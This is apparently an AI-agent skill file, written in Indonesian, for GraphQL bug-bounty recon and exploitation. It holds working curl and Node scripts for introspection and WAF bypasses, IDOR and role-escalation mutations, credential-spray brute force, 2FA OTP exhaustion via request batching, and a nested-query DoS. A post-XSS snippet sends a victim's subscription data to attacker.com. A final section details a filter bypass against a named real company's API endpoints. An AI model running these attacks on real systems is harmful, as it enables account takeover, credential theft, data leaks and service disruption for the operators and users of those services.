---
name: graphql-recon
description: GUNAKAN SKILL INI setiap kali target mengekspos endpoint GraphQL. Mencakup introspeksi, enumerasi mutation, IDOR via query GraphQL, serangan batch query, dan penemuan field tersembunyi. Jalankan selama recon jika /graphql ada.
---

# Recon & Pengujian GraphQL

## Step 0 — Siapkan GraphQL di Caido
Request GraphQL hanyalah request POST — gunakan Caido Replay untuk semua pengujian.

**Mencegat traffic GraphQL:**
1. Jelajahi aplikasi secara normal dengan browser yang di-proxy melalui Caido
2. Filter riwayat: cari `/graphql` atau `Content-Type: application/json` dengan `query {` di body
  3. Kirim request GraphQL apa pun ke Replay untuk dimodifikasi
  
  **Menggunakan GraphQL IDE (opsional tetapi berguna):**
  - Altair GraphQL Client: [altairgraphql.dev](https://altairgraphql.dev) — gratis, berjalan di Windows/Mac/Linux
  - Set endpoint ke `https://target.com/graphql`
  - Set proxy ke `127.0.0.1:8080` di pengaturan Altair → semua request lewat Caido
  
  ---
  
  ## Step 1 — Temukan Endpoint
  ```
  Common GraphQL endpoints to check:
  /graphql          /api/graphql       /v1/graphql
  /query            /api/query         /gql
  ```
  
  Deteksi — kirim request POST ini (gunakan Caido Replay):
  ```
  POST /graphql HTTP/1.1
  Host: target.com
  Content-Type: application/json
  
  {"query":"{__typename}"}
  ```
  Response `{"data":{"__typename":"Query"}}` = GraphQL terkonfirmasi.
  
  ---
  
  ## Step 2 — Query Introspeksi (+ Bypass Saat Dinonaktifkan)
  Jalankan ini dulu. Jika introspeksi diaktifkan, Anda mendapatkan skema penuh.
  
  ```graphql
  query IntrospectionQuery {
    __schema {
      queryType { name }
      mutationType { name }
      types {
        name
        kind
        fields {
          name
          type { name kind }
          args { name type { name kind } }
        }
      }
    }
  }
  ```
  
  **Apa yang dicari dalam skema:**
  - Tipe: `User`, `Admin`, `Organization`, `Subscription`, `Invoice`, `Role`
  - Mutation: apa pun dengan `update`, `set`, `change`, `reset`, `delete`, `create`, `admin`
  - Field tersembunyi yang tidak terlihat di UI
  - Field yang terlihat seperti operasi internal/admin
  
  **Hasil introspeksi penuh terlalu besar?** Tempel JSON ke [ivangoncharov.github.io/graphql-voyager](https://ivangoncharov.github.io/graphql-voyager/) untuk memvisualisasikan skema sebagai graf.
  
  ### Bypass Introspeksi (Saat Diblokir)
  
  Banyak server produksi memblokir `__schema` tetapi membiarkan vektor introspeksi lain terbuka:
  
  ```graphql
  # Bypass 1 — __type on a known type name (often not blocked)
  query { __type(name: "User") { fields { name type { name } } } }
  query { __type(name: "Query") { fields { name args { name } } } }
  query { __type(name: "Mutation") { fields { name args { name } } } }
  
  # Bypass 2 — Field suggestions (Apollo exposes these by default)
  # Send a query with a typo — Apollo says "Did you mean X?"
  query { usr { id } }    # → "Did you mean 'user'?"
  query { userr { id } }  # → "Did you mean 'users'?"
  # Mine suggestions to reconstruct field names without introspection
  
  # Bypass 3 — Fragment on __Schema (some WAFs miss this)
  query { ...F } fragment F on __Schema { types { name } }
  
  # Bypass 4 — Lowercase or alternate casing
  query { __Schema { types { name } } }
  query { __SCHEMA { types { name } } }
  
  # Bypass 5 — GET request (some servers allow introspection via GET but block POST)
  GET /graphql?query={__schema{types{name}}}
  ```
  
  ### Fuzzing Field (Saat Introspeksi Sepenuhnya Diblokir)
  
  Bangun wordlist field dan fuzz terhadap tipe yang diketahui:
  
  ```bash
  # Common GraphQL field names to fuzz
  fields=(id email name role isAdmin permissions token password secret apiKey
  createdAt updatedAt deletedAt phone address billing subscription
  orgId teamId workspaceId userId accountId ownerId adminId
  status active enabled verified locked suspended deleted
  plan tier level scope type category metadata config settings)
  
  # Send each as a query field and check error messages
  for field in "${fields[@]}"; do
    echo -n "$field: "
    curl -s -X POST https://target.com/graphql \
    -H "Content-Type: application/json" \
    -H "Authorization: Bearer [REDACTED] \
    -d "{\"query\":\"{ user(id: \\\"me\\\") { $field } }\"}" | \
    python3 -c "import sys,json; r=json.load(sys.stdin); print('EXISTS' if 'data' in r else r.get('errors',[{}])[0].get('message','?')[:60])"
    done
    ```
    
    Field yang mengembalikan data (bukan "field does not exist") → tambahkan ke peta skema Anda.
    
    ---
    
    ## Step 3 — IDOR via Parameter Query
    Setelah Anda memiliki skema, uji setiap query objek dengan ID pengguna lain:
    
    ```graphql
    # Standard IDOR
    query {
      user(id: "victim_id") {
        id
        email
        name
        role
        permissions
      }
    }
    
    # Nested object access
    query {
      user(id: "victim_id") {
        id
        email
        orders { id total items }
        billingInfo { card last4 }
        organization { id name members { email role } }
      }
    }
    
    # Try accessing admin-only fields with a user token
    query {
      user(id: "victim_id") {
        internalNotes
        adminFlags
        auditLog { action timestamp }
      }
    }
    ```
    
    ---
    
    ## Step 4 — Pengujian Mutation
    Uji setiap mutation dengan ID pengguna lain atau payload eskalasi privilege:
    
    ```graphql
    # Email change (Chain #1 entry point)
    mutation {
      updateUser(id: "victim_id", email: "attacker@attacker.com") {
        id
        email
      }
    }
    
    # Role escalation
    mutation {
      updateUser(id: "your_id", role: "ADMIN") { role }
    }
    mutation {
      setUserRole(userId: "your_id", role: "ADMIN") { success }
    }
    
    # Password reset
    mutation {
      resetPassword(userId: "victim_id") { resetToken }
    }
    
    # Disable 2FA (Chain #20 entry point)
    mutation {
      disableTwoFactor(userId: "victim_id") { success }
    }
    
    # Delete another user's data
    mutation {
      deleteUser(id: "victim_id") { success }
    }
    
    # Org/team privilege escalation
    mutation {
      addMemberToOrg(orgId: "victim_org", userId: "your_id", role: "ADMIN") { role }
    }
    ```
    
    ---
    
    ## Step 5 — IDOR Batch Query
    GraphQL memungkinkan beberapa query dalam satu request. Gunakan untuk enumerasi massal:
    
    ```graphql
    # Batch user data access
    query {
      user1: user(id: "your_id") { email name }
      user2: user(id: "victim_id_1") { email name }
      user3: user(id: "victim_id_2") { email name }
    }
    
    # Enumerate user IDs (if numeric)
    query {
      u1: user(id: "1") { email }
      u2: user(id: "2") { email }
      u3: user(id: "3") { email }
    }
    ```
    
    ---
    
    ## Step 6 — Introspeksi Dinonaktifkan? Coba Saran Field
    Jika introspeksi diblokir, GraphQL masih mengisyaratkan nama field:
    
    ```graphql
    # Send a slightly wrong field name
    query { user(id: "1") { emai } }
    # Response may suggest: "Did you mean 'email'?"
    
    # Common fields to probe by guessing:
    query {
      user(id: "1") {
        id email name role permissions isAdmin
        organization team billing subscription
        internalId adminFlags auditLog
      }
    }
    ```
    
    **Tool untuk bruteforce field otomatis:**
    ```bash
    # Clairvoyance — discovers hidden fields when introspection is disabled
    # Install: pip install clairvoyance --break-system-packages
    # Windows: pip install clairvoyance
    clairvoyance -u https://target.com/graphql -H "Authorization: Bearer [REDACTED] -o schema.json
    ```
    
    ---
    
    ## Step 6b — Bypass Introspeksi Spesifik Engine
    
    Saat introspeksi `__schema` standar mengembalikan error atau hasil kosong, coba path spesifik engine ini sebelum menyerah:
    
    **Apollo Server (paling umum di stack Node.js):**
    ```
    # Schema SDL sometimes served directly
    GET /graphql/schema.graphql
    GET /graphql/schema.json
    GET /api/graphql/schema.graphql
    
    # Apollo sandbox / Studio still open (common in staging)
    GET /graphql → check if Apollo Sandbox UI loads in browser
    
    # Sometimes bypasses programmatic disable:
    GET /graphql?query={__schema{types{name}}}
    ```
    
    **GraphQL Playground / GraphiQL IDE (periksa apakah berjalan):**
    ```
    /graphiql
    /graphql/playground
    /api/explorer
    /_graphql
    /altair
    ```
    Muat salah satu ini di browser yang di-proxy melalui Caido — jika IDE-nya termuat, introspeksi diaktifkan di sana.
    
    **Introspeksi parsial via `__type` (sering tidak dinonaktifkan saat `__schema` dinonaktifkan):**
    ```graphql
    # Query individual types — often unblocked even when full introspection is off
    { __type(name: "User") { fields { name type { name kind } } } }
    { __type(name: "Query") { fields { name args { name type { name } } } } }
    { __type(name: "Mutation") { fields { name args { name type { name } } } } }
    { __type(name: "Admin") { fields { name } } }
    { __type(name: "Subscription") { fields { name } } }
    ```
    
    **Alias untuk melewati batas kedalaman/kompleksitas:**
    ```graphql
    query bypass {
      a: __schema { types { name kind } }
    }
    ```
    
    ---
    
    ## Step 7 — Bypass Otorisasi pada Mutation
    Uji apakah pengguna tanpa autentikasi atau berhak istimewa rendah dapat mengakses mutation:
    
    1. Jalankan mutation tanpa header Authorization
    2. Jalankan mutation dengan token pengguna berhak istimewa rendah pada mutation berhak istimewa tinggi
    3. Jalankan mutation dengan token kedaluwarsa
    4. Periksa apakah perlindungan CSRF ada pada mutation GraphQL (sering hilang)
    
    **Uji CSRF untuk GraphQL:**
    Jika `Content-Type: application/x-www-form-urlencoded` diterima pada endpoint GraphQL → CSRF mungkin. GraphQL biasanya memerlukan JSON, tetapi beberapa implementasi menerima form-encoded.
    
    ---
    
    ## Step 7b — Batching Array JSON (Bypass Rate Limit + Brute Force)
    Berbeda dari alias batching — bungkus seluruh body JSON dalam array. Banyak server mendukung ini di lapisan transport (Apollo, express-graphql). Properti kuncinya: **API gateway melihat 1 request HTTP; mesin GraphQL mengeksekusi N query**. Rate limit yang diterapkan di level request dilewati sepenuhnya.
    
    **Langkah 1 — Deteksi**
    ```bash
    # Single query baseline
    curl -s -X POST https://target.com/graphql \
    -H "Content-Type: application/json" \
    -d '{"query":"{ __typename }"}'
    # → {"data":{"__typename":"Query"}}
    
    # Wrap in array — if server returns a JSON array, batching is supported
    curl -s -X POST https://target.com/graphql \
    -H "Content-Type: application/json" \
    -d '[{"query":"{ __typename }"},{"query":"{ __typename }"}]'
    # Supported: [{"data":{"__typename":"Query"}},{"data":{"__typename":"Query"}}]
    # Unsupported: {"errors":[{"message":"..."}]} or 400
    ```
    
    **Langkah 2 — Konfirmasi Bypass Rate Limit**
    ```bash
    # If there's a rate limit (e.g. 10 req/min), send 50 queries in 1 request
    # Generate array payload:
    node -e "
    const queries = Array.from({length: 50}, (_, i) =>
    ({query: '{ user(id: \"' + i + '\") { id email } }'}));
    console.log(JSON.stringify(queries));
    " > _tmp/batch_payload.json
    
    curl -s -X POST https://target.com/graphql \
    -H "Content-Type: application/json" \
    -H "Authorization: Bearer [REDACTED] \
    -d @_tmp/batch_payload.json | node -e "
    const r = JSON.parse(require('fs').readFileSync('/dev/stdin','utf8'));
    console.log('Batch size:', r.length, '| Errors:', r.filter(x=>x.errors).length);
    "
    ```
    
    **Langkah 3 — Brute Force Login via Mutation Ter-batch**
    ```bash
    # Generate credential spray payload (username fixed, password list)
    node -e "
    const passwords = ['admin123','password1','qwerty','123456','letmein','password','admin','welcome'];
    const queries = passwords.map(p => ({
      query: 'mutation { login(username: \"admin@target.com\", password: \"' + p + '\") { token } }'
    }));
    console.log(JSON.stringify(queries));
    " > _tmp/batch_bruteforce.json
    
    curl -s -X POST https://target.com/graphql \
    -H "Content-Type: application/json" \
    -d @_tmp/batch_bruteforce.json | node -e "
    const r = JSON.parse(require('fs').readFileSync('/dev/stdin','utf8'));
    r.forEach((res, i) => {
      if (res.data && res.data.login && res.data.login.token)
        console.log('HIT index', i, '→ token:', res.data.login.token);
    });
    "
    ```
    
    **Langkah 4 — Bypass OTP 2FA via Array Batching**
    ```bash
    # If 2FA submission has rate limit — bypass by batching all 6-digit codes in one request
    # Split into chunks (some servers cap batch size at 100-500)
    node -e "
    const codes = Array.from({length: 1000}, (_, i) => String(i).padStart(6,'0'));
    const queries = codes.map(c => ({
      query: 'mutation { submit2FA(code: \"' + c + '\") { success token } }'
    }));
    // Chunk to 100 per request
    for (let i = 0; i < queries.length; i += 100) {
      require('fs').writeFileSync('_tmp/otp_batch_' + Math.floor(i/100) + '.json',
                                  JSON.stringify(queries.slice(i, i+100)));
    }
    console.log('Written', Math.ceil(queries.length/100), 'batch files');
    " && ls _tmp/otp_batch_*.json
    ```
    
    **Langkah 5 — DoS Tingkat Aplikasi via Query Bersarang Berat dalam Batch**
    ```bash
    # Combine array batching + deep nesting for maximum server load
    node -e "
    const deep = '{ user(id: \"1\") { orders { items { product { category { parent { name } } } } } } }';
    const queries = Array.from({length: 100}, () => ({query: deep}));
    console.log(JSON.stringify(queries));
    " > _tmp/batch_dos.json
    
    # Send once — document response time delta vs single query
    # DO NOT loop. Single send is sufficient for DoS confirmation.
    curl -s -w '\nTime: %{time_total}s\n' -X POST https://target.com/graphql \
    -H "Content-Type: application/json" \
    -d @_tmp/batch_dos.json -o /dev/null
    ```
    
    | Hasil | Severity |
    |--------|----------|
    | Array batching didukung + mutation login → brute force kredensial berfungsi | P1/P2 (auth bypass) |
    | Array batching didukung + mutation 2FA → OTP exhaustion berfungsi | P1 (2FA bypass) |
    | Tidak ada rate limit yang ditegakkan pada mutation ter-batch | P2 (rate limit bypass) |
    | Batch bersarang berat menyebabkan response >30s atau 5xx | P3 (DoS — periksa kebijakan program) |
    | Array batching terdeteksi tetapi semua mutation bernilai tinggi di-rate-limit per-operasi | Catat di leads, turunkan prioritas |
    
    **Catatan scope:** Temuan DoS OOS di banyak program — periksa sebelum mengirim. Auth bypass via batch brute force selalu dalam scope.
    
    ---
    
    ## Step 7c — Alias-based Mutation Batching (Rate Limit Bypass — Single Object)
    Berbeda dari array batching. Satu objek JSON, beberapa alias memanggil mutation yang sama. Server yang memblokir format array `[{}, {}]` sering masih mengizinkan ini. Rate limit yang diterapkan per request HTTP (bukan per pemanggilan resolver) dilewati.
    
    ```graphql
    # Credential spray — 8 attempts in 1 request, 1 HTTP request counted
    mutation {
      m1: login(username: "admin@target.com", password: [REDACTED]) { token }
      m2: login(username: "admin@target.com", password: [REDACTED]) { token }
      m3: login(username: "admin@target.com", password: [REDACTED])    { token }
      m4: login(username: "admin@target.com", password: [REDACTED])    { token }
      m5: login(username: "admin@target.com", password: [REDACTED])   { token }
      m6: login(username: "admin@target.com", password: [REDACTED])  { token }
      m7: login(username: "admin@target.com", password: [REDACTED])    { token }
      m8: login(username: "admin@target.com", password: [REDACTED])    { token }
    }
    ```
    
    ```bash
    # Script to generate alias-batched payload (100 passwords)
    node -e "
    const passwords = require('fs').readFileSync('_tmp/passwords.txt','utf8') // daftar password uji Anda sendiri (satu per baris)
    .split('\n').slice(0,100).filter(Boolean);
    const aliases = passwords.map((p,i) =>
    'a' + i + ': login(username: \"admin@target.com\", password: \"' + p.replace(/\"/g,'') + '\") { token }');
    const query = 'mutation {\n  ' + aliases.join('\n  ') + '\n}';
    console.log(JSON.stringify({query}));
    " > _tmp/alias_batch.json
    
    curl -s -X POST https://target.com/graphql \
    -H "Content-Type: application/json" \
    -d @_tmp/alias_batch.json | node -e "
    const r = JSON.parse(require('fs').readFileSync('/dev/stdin','utf8'));
    const hits = Object.entries(r.data||{}).filter(([k,v]) => v && v.token);
    if (hits.length) console.log('HIT:', hits);
    else console.log('No hits in this batch');
    "
    ```
    
    **Varian bypass 2FA — alias semua OTP 6 digit:**
    ```bash
    node -e "
    const codes = Array.from({length: 200}, (_,i) => String(i).padStart(6,'0'));
    const aliases = codes.map((c,i) =>
    'c' + i + ': submit2FA(code: \"' + c + '\") { success token }');
    console.log(JSON.stringify({query: 'mutation {\n  ' + aliases.join('\n  ') + '\n}'}));
    " > _tmp/alias_2fa_chunk1.json
    ```
    
    | Hasil | Severity |
    |--------|----------|
    | Alias batching berfungsi + login → brute force kredensial | P1/P2 |
    | Alias batching berfungsi + 2FA → OTP exhaustion | P1 |
    | Server memblokir array `[{}]` tetapi mengizinkan alias batching | Catat kedua vektor terpisah |
    
    ---
    
    ## Step 7d — Penyalahgunaan Automatic Persisted Queries (APQ)
    APQ memungkinkan klien mengirim hash SHA-256 dari sebuah query alih-alih body query penuh. WAF memeriksa string query — APQ mengirim tanpa string query. Bypass WAF terkonfirmasi pada Apollo.
    
    **Deteksi:**
    ```bash
    # Calculate hash of a simple query
    HASH=$(node -e "
    const crypto = require('crypto');
    const q = '{ __typename }';
    console.log(crypto.createHash('sha256').update(q).digest('hex'));
    ")
    
    # First request with hash only (no query body)
    curl -s -X POST https://target.com/graphql \
    -H "Content-Type: application/json" \
    -d "{\"extensions\":{\"persistedQuery\":{\"version\":1,\"sha256Hash\":\"$HASH\"}}}" | node -e "
    const r = JSON.parse(require('fs').readFileSync('/dev/stdin','utf8'));
    // 'PersistedQueryNotFound' = APQ supported; execute with full body to register
    // 'PersistedQueryNotSupported' = APQ disabled
    console.log(JSON.stringify(r.errors||r.data));
    "
    
    # Register the query (send both hash + query body)
    curl -s -X POST https://target.com/graphql \
    -H "Content-Type: application/json" \
    -d "{\"query\":\"{ __typename }\",\"extensions\":{\"persistedQuery\":{\"version\":1,\"sha256Hash\":\"$HASH\"}}}"
    ```
    
    **Bypass WAF — kirim query yang diblokir via hash APQ:**
    ```bash
    # If WAF blocks introspection query by keyword, register it via APQ
    INTRO_QUERY='{"query":"{__schema{types{name}}}"}'
    
    # Step 1 — compute hash
    INTRO_HASH=$(node -e "
    const c=require('crypto');
    const q='{__schema{types{name}}}';
    console.log(c.createHash('sha256').update(q).digest('hex'));
    ")
    
    # Step 2 — register (sends full query, WAF may inspect this one)
    curl -s -X POST https://target.com/graphql -H "Content-Type: application/json" \
    -d "{\"query\":\"{__schema{types{name}}}\",\"extensions\":{\"persistedQuery\":{\"version\":1,\"sha256Hash\":\"$INTRO_HASH\"}}}"
    
    # Step 3 — subsequent requests send hash only — WAF sees no query string
    curl -s -X POST https://target.com/graphql -H "Content-Type: application/json" \
    -d "{\"extensions\":{\"persistedQuery\":{\"version\":1,\"sha256Hash\":\"$INTRO_HASH\"}}}"
    ```
    
    **Probe APQ cache poisoning:**
    ```bash
    # Send a wrong hash for a known query — reveals if server validates hash integrity
    curl -s -X POST https://target.com/graphql -H "Content-Type: application/json" \
    -d '{"query":"{ __typename }","extensions":{"persistedQuery":{"version":1,"sha256Hash":"aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa"}}}'
    # If server executes the query with a bad hash → no hash validation → APQ cache poisoning possible
    ```
    
    ---
    
    ## Step 9 — Penyalahgunaan Subscription (Transport WebSocket)
    Subscription GraphQL menggunakan WebSocket. Handshake WS adalah HTTP GET → upgrade. Penegakan auth pada WS sering lebih lemah daripada pada endpoint POST HTTP.
    
    **Penyiapan di Caido:**
    Caido mencegat frame WebSocket. Filter riwayat untuk entri protokol `WS` atau cari `graphql-ws` atau `subscriptions-transport-ws` di header upgrade WS.
    
    **Deteksi — temukan endpoint subscription:**
    ```bash
    # Standard paths
    wss://target.com/graphql
    wss://target.com/subscriptions
    wss://target.com/ws
    wss://target.com/api/graphql
    
    # Check introspection for subscription type
    query { __schema { subscriptionType { name fields { name args { name } } } } }
    ```
    
    **Bypass auth — token hilang pada upgrade WS:**
    ```bash
    # GraphQL WS protocol sends auth in the connection_init message, not HTTP headers
    # Some servers accept connection without a valid token in connection_init
    # Test: initiate WS without Authorization header, send connection_init with empty/no token
    
    node -e "
    const WebSocket = require('ws');
    const ws = new WebSocket('wss://target.com/graphql', ['graphql-ws']);
    ws.on('open', () => {
      ws.send(JSON.stringify({type:'connection_init', payload:{}})); // no auth
    });
    ws.on('message', d => console.log('MSG:', d.toString()));
    ws.on('error', e => console.log('ERR:', e.message));
    " 2>/dev/null || echo 'ws module not installed — test manually in browser devtools'
    ```
    
    **IDOR via parameter subscription:**
    ```graphql
    # Subscribe to another user's data feed
    subscription {
      orderUpdates(userId: "victim_user_id") {
        id status total items { name price }
      }
    }
    
    # Subscribe to org-level events with cross-tenant ID
    subscription {
      orgEvents(orgId: "other_org_id") {
        event type payload
      }
    }
    ```
    
    **Eksfil via subscription (chain pasca-XSS):**
    ```javascript
    // If stored XSS is found — subscribe to real-time data and exfil continuously
    const ws = new WebSocket('wss://target.com/graphql', ['graphql-ws']);
    ws.onopen = () => {
      ws.send(JSON.stringify({type:'connection_init', payload:{Authorization: 'Bearer ' + getTokenFromStorage()}}));
      ws.send(JSON.stringify({id:'1', type:'subscribe', payload:{query:'subscription { userActivity { action data } }'}}));
    };
    ws.onmessage = e => fetch('https://attacker.com/log?d=' + btoa(e.data));
    ```
    
    | Hasil | Severity |
    |--------|----------|
    | Koneksi WS diterima tanpa token auth | P1/P2 — akses data real-time tanpa autentikasi |
    | Subscription IDOR — feed korban dapat diakses | P2 |
    | Token diterima pada WS tetapi ditolak pada POST | Auth tidak konsisten — catat scope untuk auth sweep |
    
    ---
    
    ## Step 10 — Pengungkapan Berbasis Error + Type Confusion + Recon Deprecation
    
    ### 10a — Pengungkapan Informasi Berbasis Error
    Query malformed memicu error verbose di server pengembangan dan produksi yang salah konfigurasi.
    
    ```bash
    # Trigger stack trace
    curl -s -X POST https://target.com/graphql -H "Content-Type: application/json" \
    -d '{"query":"{ __typename { invalid } }"}' | node -e "
    const r = JSON.parse(require('fs').readFileSync('/dev/stdin','utf8'));
    (r.errors||[]).forEach(e => console.log(JSON.stringify(e,null,2)));
    "
    
    # Check for extensions.exception in error (Apollo dev mode)
    # Reveals: stack trace, file paths, resolver names, internal type names
    # Look for: extensions.exception.stacktrace, extensions.code, extensions.exception.message
    ```
    
    Pola kebocoran umum:
    ```
    "message": "Cannot read property 'id' of undefined at /app/src/resolvers/user.js:47"
    "extensions": {"code": "INTERNAL_SERVER_ERROR", "exception": {"stacktrace": [...]}}
    "message": "Field \"adminPanel\" of type \"AdminPanel\" must have a selection of subfields"
    ```
    Yang terakhir — "Field X of type Y must have selection" — membocorkan nama tipe bahkan ketika introspeksi dinonaktifkan.
    
    ```bash
    # Mine type names from error messages
    for type in User Admin Organization Team Subscription Invoice PaymentMethod Secret InternalConfig; do
      resp=$(curl -s -X POST https://target.com/graphql -H "Content-Type: application/json" \
      -H "Authorization: Bearer [REDACTED] \
      -d "{\"query\":\"{ $(echo $type | tr '[:upper:]' '[:lower:]') { } }\"}")
      echo "$type: $(echo $resp | node -e "process.stdin.resume();let d='';process.stdin.on('data',c=>d+=c);process.stdin.on('end',()=>{try{const r=JSON.parse(d);console.log((r.errors||[{message:'OK'}])[0].message.slice(0,80))}catch(e){console.log('parse error')}})")"
      done
      ```
      
      ### 10b — Type Confusion Node Interface (Pola Relay)
      API bergaya Relay mengekspos query `node(id: ID!)` yang menerima ID objek global. ID biasanya `base64(TypeName:internalId)`. Menukar prefix tipe mengakses tipe objek berbeda dengan ID internal yang sama.
      
      ```bash
      # Decode an existing node ID
      node -e "
      const id = 'USER_BASE64_ID_HERE';
      console.log(Buffer.from(id, 'base64').toString());
      // Output: User:12345
      "
      
      # Re-encode with Admin type
      node -e "
      console.log(Buffer.from('Admin:12345').toString('base64'));
      "
      
      # Query with Admin-typed ID
      curl -s -X POST https://target.com/graphql -H "Content-Type: application/json" \
      -H "Authorization: Bearer [REDACTED] \
      -d "{\"query\":\"{ node(id: \\\"ADMIN_ENCODED_ID\\\") { ...on Admin { id email permissions adminPanel { users { email role } } } } }\"}"
      ```
      
      Juga uji dengan tipe lain: `Organization`, `Team`, `Subscription`, `Invoice`.
      
      ### 10c — Kebocoran Alasan Deprecation
      Field yang deprecated membawa string `deprecationReason` yang ditetapkan developer. Ini sering berisi konteks migrasi, nama sistem internal, atau petunjuk tentang kontrol keamanan yang dihapus.
      
      ```graphql
      query {
        __schema {
          types {
            name
            fields(includeDeprecated: true) {
              name
              isDeprecated
              deprecationReason
            }
          }
        }
      }
      ```
      
      Cari alasan deprecation yang mengandung: `internal`, `admin`, `secret`, `token`, `password`, `use X instead`, `legacy`, `private`.
      
      ### 10d — Mass Assignment via Field Input Tak Terdeklarasi
      Beberapa resolver menyebarkan objek input ke panggilan update DB tanpa allowlist field. Kirim field tambahan yang tidak ada di skema yang diterbitkan.
      
      ```graphql
      # Normal update
      mutation { updateProfile(input: { name: "test" }) { id name } }
      
      # Mass assignment attempt — add fields not in schema
      mutation {
        updateProfile(input: {
          name: "test"
          role: "ADMIN"
          isAdmin: true
          permissions: ["ALL"]
          plan: "ENTERPRISE"
          verified: true
          emailVerified: true
          twoFactorEnabled: false
        }) { id name role isAdmin }
      }
      ```
      
      Jika field tambahan apa pun dipantulkan kembali di response atau berlaku → mass assignment terkonfirmasi.
      
      ---
      
      ## Step 8 — Penyalahgunaan Kedalaman Query
      ```graphql
      # Deep nesting — can cause server DoS or bypass rate limits
      query {
        user(id: "1") {
          friends {
            friends {
              friends {
                friends { id email }
              }
            }
          }
        }
      }
      ```
      Laporkan sebagai P4 (GraphQL DoS via query bersarang dalam) jika tidak ada batas kedalaman yang ditegakkan.
      
      ---
      
      ## Kontrol Biaya — GraphQL Dapat Meledakkan Request dengan Cepat
      
      Fuzzing GraphQL tanpa batas akan membakar token dan waktu. Terapkan batasan ini sebelum enumerasi luas:
      
      **Anggaran request per sesi GraphQL: maks 30 query**
      ```
      Allocation:
      - Introspection / bypass attempts:    5 queries
      - IDOR checks (user object, org):     8 queries  
      - Mutation auth testing:              8 queries
      - Batch query abuse:                  4 queries
      - Field fuzzing (if introspection blocked): 5 queries max
      - Depth/DoS test:                     1 query (submit once, don't loop)
      
      If budget exhausted with no signal → stop. Note surface. Return next session.
      ```
      
      **Batas keras field fuzzing:** Maks 20 nama field per tipe, per sesi. Gunakan subset sinyal tinggi:
      ```bash
      # Prioritised field list — test these first (most likely to reveal hidden data)
      HIGH_VALUE=(id email role isAdmin permissions token password secret apiKey
      orgId adminId ownerId plan tier status deleted suspended)
      # Only fall back to the full list if high-value fields return "does not exist" for all
      ```
      
      **Batas kedalaman:** Jangan pernah bersarang lebih dari 4 level dalam satu query uji. Pengujian lebih dalam memerlukan konfirmasi kerentanan aktual terlebih dahulu.
      
      **Timeout per query:** 10 detik. Jika query menggantung lebih dari 10s, matikan dan tandai sebagai permukaan DoS potensial — jangan retry dalam loop.
      
      ---
      
      ## Checklist Cepat per Target GraphQL
      - [ ] Introspeksi diaktifkan? → petakan skema penuh; periksa deprecationReasons untuk kebocoran
      - [ ] Dapatkah pengguna query ID pengguna lain? → cek IDOR
      - [ ] Dapatkah pengguna mengakses field khusus admin? → cek otorisasi
      - [ ] Dapatkah pengguna memanggil mutation privilege dengan token pengguna? → cek privesc
      - [ ] JSON array batching didukung? → bypass rate limit, brute force, bypass 2FA
      - [ ] Alias mutation batching berfungsi? → vektor bypass rate limit terpisah
      - [ ] APQ didukung? → bypass WAF via request hash-only
      - [ ] Subscription terekspos? → bypass auth WS, IDOR via parameter sub
      - [ ] Interface node(id:) ada? → type confusion dengan ID base64 yang di-encode ulang
      - [ ] Pesan error verbose? → stack trace, nama tipe internal
      - [ ] Field input tambahan dipantulkan/diterapkan? → mass assignment
      - [ ] CSRF pada mutation? → POST form-encoded atau mutation GET diterima
      - [ ] Beberapa endpoint GraphQL? → diff skema, endpoint internal mungkin mengekspos lebih banyak
      
      ---
      
      ## Jalur Eskalasi (GraphQL → Severity Tinggi)
      
      | Temuan | Eskalasi | Severity |
      |---------|-----------|---------|
      | Mutation admin dapat diakses tanpa autentikasi | Panggil langsung → eskalasi ke P1 | P1 |
      | Query pengguna mengembalikan data pengguna lain (IDOR) | Ekstrak PII: email, alamat, billing → P2 | P2 |
      | Mutation role menerima "ADMIN" | Eskalasi akun Anda → akses admin penuh | P1 |
      | Batch query: tanpa auth per-objek | Enumerasi semua ID pengguna → kebocoran data massal | P1–P2 |
      | JSON array batching + mutation login → brute force | Credential spray → ATO | P1/P2 |
      | Alias batching + mutation 2FA → OTP exhaustion | Bypass 2FA → ATO | P1 |
      | APQ + bypass WAF → query terblokir dieksekusi | Introspeksi/injeksi melalui WAF | P2 |
      | Subscription WS diterima tanpa auth | Data real-time tanpa autentikasi | P1/P2 |
      | Type confusion node(id:) → akses objek admin | Data admin via token pengguna | P1/P2 |
      | Field input mutation tambahan → role/plan berubah | Mass assignment → eskalasi privilege | P1/P2 |
      | Mutation diterima dengan body form-encoded | CSRF pada aksi tingkat akun → P3 | P3 |
      | Error verbose mengungkap stack trace / nama tipe | Gunakan untuk rekonstruksi skema, chain dengan IDOR | P4/Info |
      | Tidak ada batas kedalaman pada query bersarang | Konfirmasi DoS → quick win P4, kirim di hari yang sama | P4 |
      | Introspeksi mengungkap tipe secret/internal | Periksa field untuk kredensial atau token internal | Bervariasi |
      
      Setelah IDOR atau bypass mutation GraphQL apa pun terkonfirmasi → segera jalankan `/chain-builder` untuk menilai potensi chain dengan gadget `03-auth-sweep` atau `05-privesc`.
      
      ## Pola GraphQL terbukti dari sesi 2026-04/05 (THG horizon)
      
      ### Perbedaan endpoint GraphQL customer-facing vs internal-facing
      
      Pola THG: `horizon-api.www.<brand>.<tld>/graphql` adalah endpoint customer-facing (memfilter mutation tertentu); `<brand>-<region>.api.thehut.net/graphql` adalah sibling "App API" yang mengekspos resolver SAMA tanpa filter customer-facing.
      
      ```bash
      # Step 1 — login on App API to capture token (App API returns the `token` field; customer-facing doesn't)
      curl https://<brand>-<region>.api.thehut.net/graphql -d '{"query":"mutation { login(input: { username: \"<email>\", password: [REDACTED] }) { error token customer { id } } }"}'
      
      # Step 2 — confirm filter on customer-facing
      curl https://horizon-api.www.<brand>.com/graphql -d '{"query":"mutation { redeemPoints(redemptionId: 1) }"}'
      # → "Field redeemPoints is not available." (filter active)
      
      # Step 3 — use the App API + Authorization: Opaque <token>
      curl https://<brand>-<region>.api.thehut.net/graphql \
      -H 'Authorization: Opaque <token>' \
      -d '{"query":"mutation { redeemPoints(redemptionId: 1) }"}'
      # → mutation executes (returns RedemptionResult enum)
      ```
      
      Filter `OperationNotSupported` customer-facing adalah batas HANYA sisi klien yang dianggap THG privat tetapi tidak ditegakkan di seluruh platform. Diff skema antara customer-facing dan App API untuk menemukan setiap operasi "berniat-privat" yang sekarang dapat dijangkau via endpoint sibling dengan auth pelanggan yang sama.
      
      **Generalisasi**: setiap kali layanan memiliki beberapa endpoint GraphQL (customer/admin, mobile/web, internal/eksternal), introspeksi SEMUANYA dan diff. Yang "privat" yang diekspos secara tidak sengaja adalah bug-nya.
